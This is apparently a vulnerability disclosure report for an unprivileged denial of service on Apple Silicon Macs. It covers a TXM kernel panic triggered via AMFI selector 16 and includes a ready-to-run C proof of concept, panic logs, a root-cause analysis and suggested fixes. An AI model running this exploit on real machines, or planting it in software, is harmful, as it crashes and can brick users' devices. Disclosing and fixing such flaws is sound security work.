# Unprivileged TXM Kernel Panic via AMFI UserClient (completeSecurityBootMode)

## Summary

An unprivileged local process can trigger a kernel panic in the Trusted Execution Monitor (TXM) by calling AMFI UserClient selector 16 (`completeSecurityBootMode`). TXM is the hardware-enforced code signing engine running at GXF GL0 privilege level on Apple Silicon. The selector transitions TXM's boot security state machine, but when called after boot completion, TXM panics with code 0x1A ("invalid secure boot state") instead of returning an error. No entitlements, root privileges, or sandbox escape are required.

This vulnerability was confirmed on two separate machines with different Apple Silicon chips. On one machine (MacBook Air M5), the TXM panic rendered the device unbootable, requiring Apple service for hardware recovery.

## Affected Products

- macOS 26.3.1 (25D2128) — MacBook Air M5 (T8142)
- macOS 26.3.2 (25D2140) — MacBook Neo (Mac17,5, A18 Pro / t8140)
- Likely all macOS systems running Apple Silicon with TXM (A17 Pro and later, M3 and later)

TXM is a universal binary (not chip-specific). The AMFI kext and UserClient interface are present on all macOS installations.

iOS devices share the same AMFI kext and TXM binary, but the iOS app sandbox blocks IOServiceOpen on AppleMobileFileIntegrity. iOS applicability from a sandboxed app context was not confirmed.

## Reproduction

### Environment

- Any Mac with Apple Silicon (A17+/M3+) running macOS 26
- No Xcode, entitlements, profiles, or special configuration needed
- Unprivileged user account

### Minimal Proof of Concept

Save as `amfi_txm_panic.c`:

```c
#include <IOKit/IOKitLib.h>
#include <mach/mach.h>

int main() {
    io_service_t svc = IOServiceGetMatchingService(
        kIOMainPortDefault, IOServiceMatching("AppleMobileFileIntegrity"));
    io_connect_t conn;
    IOServiceOpen(svc, mach_task_self(), 0, &conn);
    IOObjectRelease(svc);

    uint64_t val = 0;
    IOConnectCallMethod(conn, 16, &val, 1, NULL, 0, NULL, NULL, NULL, NULL);
    // Machine will kernel panic here — TXM code 0x1A
    return 0;
}
```

Compile and run:
```bash
clang -framework IOKit -o amfi_txm_panic amfi_txm_panic.c
./amfi_txm_panic
```

The machine will immediately kernel panic.

### Selector Isolation

Binary search was performed to isolate the trigger. All other AMFI selectors were tested individually without causing a panic:

| Selector | Name | Result |
|----------|------|--------|
| 0-2 | (undocumented) | BadArgument / NotPrivileged |
| 3 | loadJitCodeDirectoryHash | BadArgument |
| 4 | flushAllValidations | SUCCESS (safe) |
| 5 | loadCompilationServiceCDHash | BadArgument |
| 9 | setDenylist | BadArgument |
| 10 | setPermissiveTCMode | BadArgument |
| 12 | turnOffDeveloperMode | BadArgument |
| 13 | garbageCollectXNUProfiles | BadArgument |
| 14 | turnOnDeveloperMode | BadArgument |
| 15 | isDeveloperModeWritable | BadArgument |
| **16** | **completeSecurityBootMode** | **TXM PANIC** |
| 17 | updateDeviceState | SUCCESS (safe) |

Selector 11 (armSecurityBootMode) was not individually tested due to the risk of additional panics, but is suspected to also reach TXM.

## Root Cause Analysis

### Data Flow

```
Userspace (EL0)           Kernel (EL1)              TXM (GL0)
amfi_txm_panic       →    AMFI kext               →  TXM boot state machine
IOConnectCallMethod       externalMethod dispatch     completeSecurityBootMode
  selector 16             AppleMobileFileIntegrity    validates state transition
  scalar_in[0] = 0       passes to TXM               state already "completed"
                                                      → panic("invalid secure
                                                         boot state: %#x")
```

User-supplied data crosses two privilege boundaries (EL0 → EL1 → GL0) without the AMFI kext rejecting the call before it reaches TXM.

### TXM Binary Analysis

The TXM firmware binary was extracted from `/System/Volumes/Preboot/.../restore/Firmware/txm.macosx.release.im4p` (IM4P container, LZFSE compressed, 491KB Mach-O arm64e after extraction).

Version: Code Signing Monitor Image4 Module 7.0.0 (AppleImage4_txm-349.60.2~559)

The binary contains the string:
```
panic: invalid secure boot state: %#x
```

This maps to panic code 0x1A. TXM's boot state machine rejects the `completeSecurityBootMode` transition (the boot state is already "completed" at this point in normal operation), but instead of returning an error to the AMFI kext, it calls panic().

### Why AMFI UserClient Opens Without Entitlements

The AppleMobileFileIntegrity IOKit service does not require any entitlements for IOServiceOpen. This was confirmed in systematic UserClient enumeration: AMFI is one of 21 services that open from any unprivileged process on macOS.

## Confirmed Panics

### Panic #1 — MacBook Neo (A18 Pro), 2026-03-13 14:32:23 EDT

```
panic(cpu 2 caller 0xfffffe0055140010):
  TXM [Panic]: [code: 0x0000001A | 1]
```

- Panicked task: PID 13725 (`amfi_struct_probe`)
- Boot session: 9E087C45-D01F-405E-B11D-3B503598A6FE
- Kernel: xnu-12377.91.3~2/RELEASE_ARM64_T8140
- Machine rebooted cleanly.

### Panic #2 — MacBook Neo (A18 Pro), 2026-03-13 15:15:02 EDT

```
panic(cpu 4 caller 0xfffffe0055698010):
  TXM [Panic]: [code: 0x0000001A | 1]
```

- Panicked task: PID 4502 (`amfi_single_sel`)
- Boot session: D720342D-360A-4FF4-B762-C9174576FD17
- Different boot session (machine had rebooted from panic #1).
- Machine rebooted cleanly.

### Panic #3 — MacBook Air M5 (T8142), 2026-03-13 ~18:00 EDT

- Triggered by the same AMFI sel 16 PoC, run to test cross-platform applicability.
- **Machine did NOT recover.** Stuck at "Loading startup options" after reboot.
- DFU mode restore via Apple Configurator 2 failed (USB disconnections during firmware transfer).
- Machine was returned to Apple for service.
- No panic log was captured (machine was unbootable).

## Impact

### Denial of Service

Any unprivileged local process can cause an immediate, unrecoverable kernel panic. No user interaction is required. The PoC is 7 lines of C code.

### Boot Loop Potential

A malicious application registered as a login item could trigger the panic on every boot, creating a boot loop. Recovery would require booting to Recovery Mode and removing the login item.

### Device Bricking (Observed)

On the MacBook Air M5, the TXM panic rendered the device unbootable. This suggests that on some hardware configurations, the TXM panic may corrupt firmware or boot state in a way that prevents normal recovery. This was observed once and not intentionally reproduced due to the destructive nature.

### CVSS 3.1 Estimate

- AV:L/AC:L/PR:N/UI:N/S:C/C:N/I:N/A:H
- Score: 7.7 (High)
- If the bricking behavior is reproducible: Score increases due to physical recovery requirement.

## Suggested Remediation

1. **AMFI kext should validate the boot state before calling into TXM.** If the boot state is already "completed," return kIOReturnNotPermitted to the caller without invoking TXM.

2. **TXM should return an error instead of panicking** when it receives an invalid state transition request. The security policy (rejecting the transition) is correct, but the error handling (panic instead of error return) is not.

3. **Require entitlements for security-critical AMFI selectors.** Selectors that interface with TXM (3, 5, 10, 11, 16) should require a private Apple entitlement, preventing unprivileged access entirely.

## Attachments

- `amfi_txm_panic.c` — Minimal 7-line PoC
- `panic-full-2026-03-13-143223.0002.panic` — Full panic log (panic #1)
- `panic-full-2026-03-13-151502.0002.panic` — Full panic log (panic #2)
- `txm.raw` — Extracted TXM Mach-O binary (491KB) showing panic string
